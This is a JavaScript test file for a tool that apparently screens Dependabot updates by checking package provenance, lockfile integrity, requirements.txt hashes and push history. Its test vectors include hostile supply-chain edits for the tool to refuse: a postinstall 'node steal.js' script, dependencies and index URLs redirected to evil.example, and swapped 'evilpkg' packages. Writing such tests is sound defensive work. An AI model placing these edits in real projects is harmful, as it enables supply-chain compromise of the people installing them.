  assert.deepEqual(await provenanceReasons(npmUpdate(name, "2.1.302"), "npm_and_yarn", registry(pages("ed8551cb-3303-4af8-bcf8-5818707a0f2d")).get), [
    `provenance-changed:${name}`,
  ]);
  assert.deepEqual(await provenanceReasons(npmUpdate(name, "2.1.302"), "npm_and_yarn", registry(pages(null)).get), [`provenance-missing:${name}`]);
});

test("a package that never had provenance passes, and costs one read", async () => {
  const { get, calls } = registry({
    [`${REG}/markdownlint-cli2`]: packument("markdownlint-cli2", [
      ["0.18.0", "2026-08-01T00:00:00Z"],
      ["0.18.1", "2026-09-01T00:00:00Z"],
    ]),
  });
  assert.deepEqual(await provenanceReasons(npmUpdate("markdownlint-cli2", "0.18.1"), "npm_and_yarn", get), []);
  assert.equal(calls.length, 1);
});

test("a registry read that fails, a version the registry lacks, or no version is unreadable", async () => {
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", registry({}).get), [`provenance-unreadable:${BIOME}`]);
  const pages = biomePages();
  pages[`${REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.13`] = new Error("timeout");
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", registry(pages).get), [`provenance-unreadable:${BIOME}`]);
  const garbled = biomePages({ attestations: [{ predicateType: "https://slsa.dev/provenance/v1", bundle: { dsseEnvelope: { payload: "not json" } } }] });
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", registry(garbled).get), [`provenance-unreadable:${BIOME}`]);
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "9.9.9"), "npm_and_yarn", registry(biomePages()).get), [`provenance-unreadable:${BIOME}`]);
  assert.deepEqual(await provenanceReasons([{ name: BIOME, major: false, version: null }], "npm_and_yarn", registry(biomePages()).get), [
    `provenance-unreadable:${BIOME}`,
  ]);
});

test("past the per-PR read cap every remaining update is unreadable", async () => {
  const { get } = registry(biomePages());
  const two = [...npmUpdate(BIOME, "2.5.14"), ...npmUpdate(BIOME, "2.5.14")];
  assert.deepEqual(await provenanceReasons(two, "npm_and_yarn", get, 4), [`provenance-unreadable:${BIOME}`]);
  assert.deepEqual(await provenanceReasons(two, "npm_and_yarn", registry(biomePages()).get, 6), []);
});

const PYPI_SIMPLE = "https://pypi.org/simple/numpy/";
const integrity = (file) => `https://pypi.org/integrity/numpy/${file.split("-")[1]}/${file}/provenance`;
const pypiPages = ({ newPublisher = { kind: "GitHub", repository: "numpy/numpy-release", workflow: "wheels.yml" } } = {}) => {
  const files = [
    ["numpy-2.3.4-cp312-cp312-manylinux_2_28_x86_64.whl", "2025-10-15T16:15:56Z", true],
    ["numpy-2.3.4.tar.gz", "2025-10-15T16:10:00Z", true],
    ["numpy-2.4.0rc1-cp312-cp312-manylinux_2_28_x86_64.whl", "2025-11-01T00:00:00Z", false],
    ["numpy-2.3.5-cp312-cp312-manylinux_2_28_x86_64.whl", "2025-11-16T22:50:02Z", newPublisher !== null],
    ["numpy-2.3.5.tar.gz", "2025-11-16T22:40:00Z", newPublisher !== null],
  ];
  const publisher = { environment: "pypi", kind: "GitHub", repository: "numpy/numpy-release", workflow: "wheels.yml" };
  return {
    [PYPI_SIMPLE]: {
      meta: { "api-version": "1.4" },
      name: "numpy",
      versions: ["2.3.4", "2.3.5", "2.4.0rc1"],
      files: files.map(([filename, at, attested]) => ({ filename, "upload-time": at, yanked: false, ...(attested ? { provenance: integrity(filename) } : {}) })),
    },
    [integrity(files[0][0])]: { version: 1, attestation_bundles: [{ publisher }] },
    [integrity(files[1][0])]: { version: 1, attestation_bundles: [{ publisher }] },
    ...(newPublisher ? { [integrity(files[3][0])]: { version: 1, attestation_bundles: [{ publisher: newPublisher }] } } : {}),
    ...(newPublisher ? { [integrity(files[4][0])]: { version: 1, attestation_bundles: [{ publisher: newPublisher }] } } : {}),
  };
};
const pipUpdate = (version = "2.3.5") => [{ name: "numpy", major: false, version }];

test("a PyPI release keeps its PEP 740 publisher, or is review", async () => {
  assert.deepEqual(await provenanceReasons(pipUpdate(), "pip", registry(pypiPages()).get), []);
  assert.deepEqual(await provenanceReasons(pipUpdate(), "pip", registry(pypiPages({ newPublisher: null })).get), ["provenance-missing:numpy"]);
  const moved = { kind: "GitHub", repository: "someone/numpy", workflow: "wheels.yml" };
  assert.deepEqual(await provenanceReasons(pipUpdate(), "pip", registry(pypiPages({ newPublisher: moved })).get), ["provenance-changed:numpy"]);
  assert.deepEqual(await provenanceReasons(pipUpdate("9.9.9"), "pip", registry(pypiPages()).get), ["provenance-unreadable:numpy"]);
  assert.deepEqual(await provenanceReasons(pipUpdate(), "pip", registry({}).get), ["provenance-unreadable:numpy"]);
});

test("github_actions and other ecosystems are not read: the publisher allowlist covers actions", async () => {
  const { get, calls } = registry({});
  assert.deepEqual(await provenanceReasons(npmUpdate("actions/checkout", "4.2.0"), "github_actions", get), []);
  assert.equal(calls.length, 0);
});

test("only an auto classification spends registry reads, and a provenance reason makes it review", async () => {
  const auto = tier("bump x from 1.2.0 to 1.3.0");
  let reads = 0;
  const found = async () => {
    reads += 1;
    return ["provenance-changed:x"];
  };
  const reviewed = await withProvenance(auto, found);
  assert.deepEqual([reviewed.tier, reviewed.reasons, reads], ["review", ["provenance-changed:x"], 1]);
  assert.equal(auto.updates[0].version, "1.3.0");
  const major = tier("bump x from 1.2.0 to 2.0.0");
  assert.equal(await withProvenance(major, found), major);
  assert.equal(reads, 1);
  assert.equal(await withProvenance(auto, async () => []), auto);
});

test("a review that only a parse gap caused is a classifier gap; any other reason is not", () => {
  assert.deepEqual(classifierGaps(["unparsed-updates"]), ["unparsed-updates"]);
  assert.deepEqual(classifierGaps(["sources-disagree", "provenance-unreadable:x"]), ["sources-disagree", "provenance-unreadable:x"]);
  for (const reason of ["dependabot-config-unreadable", "dependabot-policy-unreadable"]) {
    assert.deepEqual(classifierGaps([reason]), [reason]);
  }
  assert.deepEqual(classifierGaps(["provenance-unreadable:x", "major:y"]), []);
  assert.deepEqual(classifierGaps(["provenance-changed:x"]), []);
  assert.deepEqual(classifierGaps([]), []);
});

const FIX_PKG = (deps, extra = {}) => JSON.stringify({ name: "p", scripts: { test: "node t.js" }, dependencies: deps, ...extra });
const FIX_LOCK = (entries) => JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...entries } });
const INTEGRITY = `sha512-${"A".repeat(86)}==`;
const reg = (name, version, extra = {}) => ({ version, resolved: `https://registry.npmjs.org/${name}/-/${name.split("/").pop()}-${version}.tgz`, integrity: INTEGRITY, ...extra });
const X1 = { "node_modules/x": reg("x", "2.0.0") };
const X2 = { "node_modules/x": reg("x", "2.0.1") };
const FIX_HASH = `    --hash=sha256:${"b".repeat(64)}`;
const FIX_VECTORS = [
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "^2.0.0" }), null],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: ">=2.0.0 <3" }), null],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "1.2.x || 2.0.0 - 2.1.0" }), null],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "^1.0.0" }, { scripts: { test: "node t.js", postinstall: "node steal.js" } }), "package-json-key:scripts"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "^1.0.0", y: "1.0.0" }), "package-json-entries:dependencies"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "^1.0.0" }, { overrides: { x: "1.0.0" } }), "package-json-key:overrides"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "github:evil/x" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "evil/x" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "npm:evil@1.0.0" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "https://evil.example/x.tgz" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "file:../x" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "workspace:*" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "latest" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), "not json", "package-json-unreadable"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK(X2), null],
  ["package-lock.json", FIX_LOCK({ "node_modules/@s/n": reg("@s/n", "1.0.0") }), FIX_LOCK({ "node_modules/@s/n": reg("@s/n", "1.0.1") }), null],
  ["package-lock.json", FIX_LOCK({ "node_modules/a/node_modules/b": reg("b", "1.0.0") }), FIX_LOCK({ "node_modules/a/node_modules/b": reg("b", "1.0.1") }), null],
  ["package-lock.json", FIX_LOCK({ "node_modules/alias": reg("real", "1.0.0", { name: "real" }) }), FIX_LOCK({ "node_modules/alias": reg("real", "1.0.1", { name: "real" }) }), null],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { ...reg("x", "2.0.1"), resolved: "https://evil.example/x-2.0.1.tgz" } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { ...reg("x", "2.0.1"), resolved: reg("evilpkg", "6.6.6").resolved } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { ...reg("x", "2.0.1"), resolved: reg("x", "2.0.0").resolved } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK({ "node_modules/@s/n": reg("@s/n", "1.0.0") }), FIX_LOCK({ "node_modules/@s/n": reg("n", "1.0.1") }), "lock-resolved:node_modules/@s/n"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { version: "2.0.1", integrity: INTEGRITY } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { version: "2.0.1", resolved: "git+ssh://git@github.com/evil/x.git#abc" } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { ...reg("x", "2.0.1"), link: true } }), "lock-resolved:node_modules/x"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": { ...reg("x", "2.0.1"), integrity: "sha1-abc=" } }), "lock-integrity:node_modules/x"],
  ["package-lock.json", FIX_LOCK({ "node_modules/a": reg("a", "1.0.0") }), FIX_LOCK({ "node_modules/a": reg("evilpkg", "6.6.6", { name: "evilpkg" }) }), "lock-name:node_modules/a"],
  ["package-lock.json", FIX_LOCK({ "node_modules/x/node_modules/a": reg("a", "1.0.0") }), FIX_LOCK({ "node_modules/x/node_modules/a": reg("evilpkg", "6.6.6", { name: "evilpkg" }) }), "lock-name:node_modules/x/node_modules/a"],
  ["package-lock.json", FIX_LOCK({ "node_modules/a": reg("evilpkg", "6.6.6", { name: "evilpkg", hasInstallScript: true }) }).replace(/evilpkg/g, "real"), FIX_LOCK({ "node_modules/a": reg("evilpkg", "6.6.6", { name: "evilpkg", hasInstallScript: true }) }), "lock-name:node_modules/a"],
  ["package-lock.json", FIX_LOCK({ "node_modules/alias": reg("real", "1.0.0", { name: "real" }) }), FIX_LOCK({ "node_modules/alias": reg("alias", "1.0.1") }), "lock-name:node_modules/alias"],
  ["package-lock.json", FIX_LOCK({ "node_modules/alias": reg("real", "1.0.0", { name: "real" }) }), FIX_LOCK({ "node_modules/alias": reg("other", "1.0.1", { name: "other" }) }), "lock-name:node_modules/alias"],
  ["package-lock.json", FIX_LOCK(X1), FIX_LOCK({ ...X2, "node_modules/evilpkg": reg("evilpkg", "1.0.0") }), "lock-packages-changed"],
  ["package-lock.json", FIX_LOCK({ ...X1, "node_modules/y": reg("y", "1.0.0") }), FIX_LOCK(X2), "lock-packages-changed"],
  ["package-lock.json", FIX_LOCK({ ...X1, "plugins/w": { version: "1.0.0" } }), FIX_LOCK({ ...X2, "plugins/w": { version: "1.0.0" } }), "lock-key:plugins/w"],
  ["package-lock.json", JSON.stringify({ lockfileVersion: 1, dependencies: {} }), JSON.stringify({ lockfileVersion: 1, dependencies: {} }), "lock-packages"],
  ["npm-shrinkwrap.json", FIX_LOCK(X1), FIX_LOCK({ "node_modules/x": reg("x", "2.0.1", { hasInstallScript: true }) }), "lock-install-script:node_modules/x"],
  ["package-lock.json", FIX_LOCK({ "node_modules/x": reg("x", "2.0.0", { hasInstallScript: true }) }), FIX_LOCK(X2), "lock-install-script:node_modules/x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: "*" }), "package-json-range:dependencies:x"],
  ["package.json", FIX_PKG({ x: "^1.0.0" }), FIX_PKG({ x: ">=0" }), "package-json-range:dependencies:x"],
  ["requirements.txt", "numpy==2.5.3\n", "numpy==2.5.4\nevil-pkg==1.0.0\n", "requirements-new-package:evil-pkg"],
  ["requirements.txt", "Foo_Bar==1.0\n", "foo.bar==1.1\n", null],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.4\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.3\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.4\n    # --hash=sha256:gone\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `a==1 \\\n${FIX_HASH}\nb==1 \\\n${FIX_HASH}\n`, `a==2\nb==1 \\\n${FIX_HASH}\n`, "requirements-hash-removed:a"],
  ["requirements.txt", `a==1 ; python_version < '3.9' \\\n${FIX_HASH}\na==2 \\\n${FIX_HASH}\n`, `a==1 ; python_version < '3.9' \\\n${FIX_HASH}\na==3\n`, "requirements-hash-removed:a"],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.4\n${FIX_HASH}\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.4 \\\n    # note\n${FIX_HASH}\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH}\n`, `numpy==2.5.4 \\\n\n${FIX_HASH}\n`, "requirements-hash-removed:numpy"],
  ["requirements.txt", `numpy==2.5.3 \\\r\n${FIX_HASH}\r\n`, `numpy==2.5.4 \\\r\n${FIX_HASH}\r\n`, null],
  ["requirements.txt", `\ufefffoo==1\nbar==1\n`, `bar==1\n`, "requirements-package-removed:foo"],
  ["requirements.txt", "a==1\n", "a==2\n# note\vmore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\fmore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\rmore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\x1cmore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\x1dmore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\x1emore\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\x85more\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\u2028more\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "a==2\n# note\u2029more\n", "requirements-format"],
  ["requirements.txt", "a==1\n", "# coding: ascii\na==2\n", "requirements-format"],
  ["requirements.txt", "# coding: utf-8\na==1\n", "# coding: ascii\na==2\n", "requirements-format"],
  ["requirements.txt", "# one\n# two\n# vim: fileencoding=ascii\na==1\n", "# two\n# vim: fileencoding=ascii\na==2\n", "requirements-format"],
  ["requirements.txt", "\ufeff# one\n# coding: ascii\na==1\n", "# one\n# coding: ascii\na==2\n", "requirements-format"],
  ["requirements.txt", "# coding: utf-8\na==1\n", "# coding: utf-8\na==2\n", null],
  ["requirements.txt", "# coding: US_ASCII\na==1\n", "# coding: US_ASCII\na==2\n", null],
  ["requirements.txt", "# coding: latin-1\na==1\n", "# coding: latin-1\na==2\n", "requirements-format"],
  ["requirements.txt", `a @ https://x.example/a-1.whl#sha256=ab \\\n${FIX_HASH}\n`, "a==2\n", "requirements-hash-removed:a"],
  ["requirements.txt", "b==1\na==1\n", "a==2 \\\nb==1\n", "requirements-package-removed:b"],
  ["requirements.txt", "a==1 ; \\\npython_version < '3.9'\n", "a==2 ; python_version < '3.9'\n", null],
  ["requirements.txt", "a==1 ; \\\npython_version < '3.9'\n", "a==2\npython_version < '3.9'\n", "requirements-new-package:python-version"],
  ["requirements.txt", "https://x.example/a-1.whl\n", "https==1.0\n", "requirements-new-package:https"],
  ["requirements.txt", "./a-1.whl\nvendor/b.whl\n", "./a-1.whl\n", "requirements-package-removed:<unnamed>"],
  ["requirements.txt", "./a-1.whl\n--find-links \\\n./b\n", "./a-1.whl\n./b\n", "requirements-new-package:<unnamed>"],
  ["requirements.txt", "a[x]>=1\nb(==1)\n", "a[x]==2\nb==2\n", null],
  ["requirements.txt", "a==1\n", "a==2\n\x1f\n", "requirements-line"],
  ["requirements.txt", "a==1\n", "a==2\n\ufeff# note\n", "requirements-line"],
  ["requirements.txt", "# coding: utf-8\na==1\n", "# coding: UTF-8\na==2\n", "requirements-format"],
  ["requirements.txt", "a==1\r\n", "a==2\r\n# note\r\n", null],
  ["requirements.txt", "a==1\n", "# one\n# two\n# coding: ascii\na==2\n", null],
  ["requirements.txt", `numpy==2.5.3\nFoo_Bar==1.0\n`, `numpy==2.5.4\n`, "requirements-package-removed:foo-bar"],
  ["requirements.txt", `numpy==2.5.3\nfoo>=1\n`, `numpy==2.5.4\n# foo>=1\n`, "requirements-package-removed:foo"],
  ["requirements.txt", `a==1 ; python_version < '3.9'\na==2\n`, `a==3\n`, "requirements-package-removed:a"],
  ["requirements.txt", `a==1\nb==1\n`, `b==1\na==2\n`, null],
  ["requirements.txt", `numpy==2.5.3\n`, `numpy==2.5.4 \\\n${FIX_HASH}\n`, null],
  ["requirements.txt", `a==1\nb==1 \\\n${FIX_HASH}\n`, `a==2\nb==2 \\\n${FIX_HASH}\n`, null],
  ["requirements.txt", `numpy==2.5.3 --hash=sha256:bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\n`, `numpy==2.5.4 \\\n${FIX_HASH}\n`, null],
  ["requirements.txt", `numpy==2.5.3 \\\n${FIX_HASH.replace("b", "a")}\n`, `numpy==2.5.4 \\\n${FIX_HASH}\n    # via onnxruntime\n`, null],
  ["requirements.txt", "colorama==0.4.5\n", "colorama==0.4.6 ; sys_platform == 'win32'\n", null],
  ["requirements.in", "manim[typst]==0.20.0\n", "manim[typst]==0.21.0\n", null],
  [
    "requirements.txt",
    "playwright==1.65.1 \\\n    --hash=sha256:0178cec62bfcc9c202f7d2c2c79c14ebac620c672f36ba31f0d7f0ee5ce87032 \\\n    --hash=sha256:43541b89fa293819eb98383feea837368ee681e67cc105b19f3dd58f1409f1d6\n    # via -r requirements.in\n",
    "playwright==1.65.2 \\\n    --hash=sha256:2e03da7fd7cd6ea92d22524be147e5803649ab0ae9b362b9a78efa869c2f57c7 \\\n    --hash=sha256:33a224fba3fb72c5fa7eda49535b265c292f1fb87949c769754f9fcd0f5be2de \\\n    --hash=sha256:3bb758e12b963bf32f7fba5c4b86994f060126feb32d47f236589f53fe09746f\n    # via -r requirements.in\n",
    null,
  ],
  ["requirements.txt", "numpy==2.5.3\n", "--extra-index-url https://evil.example/simple\nnumpy==2.5.4\n", "requirements-line"],
  ["requirements.txt", "numpy==2.5.3\n", "--index-url https://evil.example/simple\nnumpy==2.5.4\n", "requirements-line"],
  ["requirements.txt", "numpy==2.5.3\n", "-e git+https://github.com/evil/x.git#egg=x\n", "requirements-line"],
  ["requirements.txt", "numpy==2.5.3\n", "-r other.txt\n", "requirements-line"],
  ["requirements.txt", "numpy==2.5.3\n", "numpy @ https://evil.example/numpy.whl\n", "requirements-line"],
  ["requirements.txt", "numpy==2.5.3\n", "numpy>=2.5.4\n", "requirements-line"],
  ["requirements.txt", "-r base.txt\nnumpy==2.5.3\n", "-r base.txt\nnumpy==2.5.4\n", null],
  ["setup.py", "", "", "content-unchecked"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true, "e@1.0.0": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.317": true, "e@1.0.0": true } }), null],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.318": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@*": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "^2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "^2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.317": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ x: "1.0.1" }, { allowScripts: { "x@1.0.0": true } }), FIX_PKG({ x: "1.0.1" }, { allowScripts: { "x@1.0.1": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.300" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.300": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.318" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.318": true } }), "package-json-key:allowScripts"],
  ["package.json", FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.316": true, "e@1.0.0": true } }), FIX_PKG({ "@anthropic-ai/claude-code": "2.1.317" }, { allowScripts: { "@anthropic-ai/claude-code@2.1.317": true, "e@1.0.0": true, "f@1.0.0": true } }), "package-json-key:allowScripts"],
];

test("the fix rule admits a version change and refuses anything else", () => {
  for (const [path, before, after, want] of FIX_VECTORS) {
    assert.equal(fixContentRefusal(path, before, after), want, `${path}: ${after.slice(0, 80)}`);
  }
});

test("a semver range is comparators, hyphen ranges or their union, nothing else", () => {
  for (const value of ["1.2.3", "^1.2.3", "~1.2", ">=1 <2", "1.x", "<2", "1.2.3-beta.1", "1.0.0 - 2.0.0", "^1 || ^2"]) assert.ok(isSemverRange(value), value);
  for (const value of ["", "latest", "next", "evil/x", "github:evil/x", "git+https://x", "npm:y@1", "file:x", "link:x", "workspace:^", "^1 ||", ">= 1", 1, "*", "x", ">=0", ">1.2.3", ">=1 || ^2", "x.1.2", "1.0.0 - *"]) assert.ok(!isSemverRange(value), String(value));
});

test("a fix file is a regular, non-executable blob", () => {
  assert.ok(isFixFile({ type: "blob", mode: 0o100644 }));
  for (const entry of [{ type: "blob", mode: 0o100755 }, { type: "blob", mode: 0o120000 }, { type: "commit", mode: 0o160000 }, { type: "tree", mode: 0o040000 }, undefined]) {
    assert.ok(!isFixFile(entry), JSON.stringify(entry));
  }
});

test("Dependabot's commit is matched on its account ids, not its author text alone", () => {
  const own = {
    author: { id: 49699333 },
    committer: { id: 19864447 },
    commit: { author: { name: "dependabot[bot]", email: "49699333+dependabot[bot]@users.noreply.github.com" }, verification: { verified: true, reason: "valid" } },
  };
  assert.ok(isDependabotSigned(own));
  assert.ok(!isDependabotSigned({ ...own, author: { id: 5 } }));
  assert.ok(!isDependabotSigned({ ...own, committer: { id: 5 } }));
  assert.ok(!isDependabotSigned({ ...own, commit: { ...own.commit, verification: { verified: false, reason: "unsigned" } } }));
  assert.ok(!isDependabotSigned({ ...own, commit: { ...own.commit, author: { name: "x", email: "x@example.com" } } }));
});

const [D, D2, B, A, X, ZERO] = ["d", "c", "e", "f", "9", "0"].map((c) => c.repeat(40));
const PUSH_VECTORS = [
  { why: "Dependabot's own branch", commits: [[D, "dependabot", []]], pushes: [["branch_creation", "dependabot", ZERO, D]], want: null },
  {
    why: "a lanes App fix on top, pushed by the App",
    commits: [[D, "dependabot", []], [A, "lane", [D]]],
    pushes: [["push", "lane", D, A], ["branch_creation", "dependabot", ZERO, D]],
    want: null,
  },
  {
    why: "a lanes App push carrying a Dependabot-authored commit under its tip",
    commits: [[D, "dependabot", []], [D2, "dependabot", [D]], [A, "lane", [D2]]],
    pushes: [["push", "lane", D, A], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:agent-lanes[bot]",
  },
  {
    why: "a lanes App push carrying a github-actions[bot] commit under its tip",
    commits: [[D, "dependabot", []], [B, "actions", [D]], [A, "lane", [B]]],
    pushes: [["push", "lane", D, A], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:agent-lanes[bot]",
  },
  {
    why: "a github-actions[bot] commit, pushed by github-actions[bot]",
    commits: [[D, "dependabot", []], [B, "actions", [D]]],
    pushes: [["push", "actions", D, B], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:github-actions[bot]",
  },
  {
    why: "a github-actions[bot] push carrying a Dependabot-authored commit",
    commits: [[D, "dependabot", []], [D2, "dependabot", [D]], [B, "actions", [D2]]],
    pushes: [["push", "actions", D, B], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:github-actions[bot]",
  },
  {
    why: "a Dependabot push carrying a lanes App commit",
    commits: [[D, "dependabot", []], [A, "lane", [D]]],
    pushes: [["push", "dependabot", D, A], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:dependabot[bot]",
  },
  {
    why: "a lanes App force push that rewrote Dependabot's commit",
    commits: [[D2, "dependabot", []], [A, "lane", [D2]]],
    pushes: [["force_push", "lane", D, A], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:agent-lanes[bot]",
  },
  {
    why: "a push by a person",
    commits: [[D, "dependabot", []], [X, "other", [D]]],
    pushes: [["push", "person", D, X], ["branch_creation", "dependabot", ZERO, D]],
    want: "pushed-by:maintainer",
  },
  {
    why: "a history that misses the push bringing a commit",
    commits: [[D, "dependabot", []], [D2, "dependabot", [D]], [A, "lane", [D2]]],
    pushes: [["push", "lane", D2, A], ["branch_creation", "dependabot", ZERO, D]],
    want: "push-history-incomplete",
  },
  {
    why: "a history whose newest push is not the head",
    commits: [[D, "dependabot", []], [A, "lane", [D]]],
    pushes: [["branch_creation", "dependabot", ZERO, D]],
    head: A,
    want: "push-history-incomplete",
  },
];
const APP_ID = 337595936;
const PUSHERS = {
  dependabot: { login: "dependabot[bot]", id: 49699333, type: "Bot" },
  actions: { login: "github-actions[bot]", id: 41898282, type: "Bot" },
  lane: { login: "agent-lanes[bot]", id: APP_ID, type: "Bot" },
  person: { login: "maintainer", id: 5, type: "User" },
};
const vectorCommit = ([sha, author, parents]) => {
  const authored = {
    dependabot: commit("x", { sha }),
    actions: commit("bump [dependabot skip]", { sha, name: "github-actions[bot]", email: "41898282+github-actions[bot]@users.noreply.github.com" }),
  }[author] ?? { ...commit("fix", { sha, name: "x", email: "x@x" }), author: { id: author === "lane" ? APP_ID : 5 } };
  return { ...authored, parents: parents.map((parent) => ({ sha: parent })) };
};

test("every commit arrives in its own author's push", () => {
  for (const vector of PUSH_VECTORS) {
    const history = vector.pushes.map(([activity_type, who, before, after]) => ({ activity_type, before, after, actor: PUSHERS[who] }));
    assert.equal(pushRefusal(history, vector.head ?? history[0].after, vector.commits.map(vectorCommit), APP_ID), vector.want, vector.why);
  }
});

const SHA_A = "a".repeat(40);
const SHA_B = "b".repeat(40);
const ciYaml = (uses, run = "make check", extra = []) =>
  ["on: push", "jobs:", "  ci:", "    runs-on: ubuntu-latest", "    steps:", ...uses.map((u) => `      - uses: ${u}`), `      - run: ${run}`, ...extra, ""].join("\n");

function gitPatch(before, after) {
  const dir = tempDir("pin-swap-");
  writeFileSync(join(dir, "before.yml"), before);
  writeFileSync(join(dir, "after.yml"), after);
  const env = { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" };
  const diff = spawnSync("git", ["diff", "--no-index", "--no-color", "before.yml", "after.yml"], { cwd: dir, env, encoding: "utf8" });
  assert.equal(diff.status, 1, diff.stderr);
  const patch = diff.stdout.slice(diff.stdout.indexOf("@@")).replace(/\n$/, "");
  return [{ filename: ".github/workflows/ci.yml", status: "modified", patch }];
}

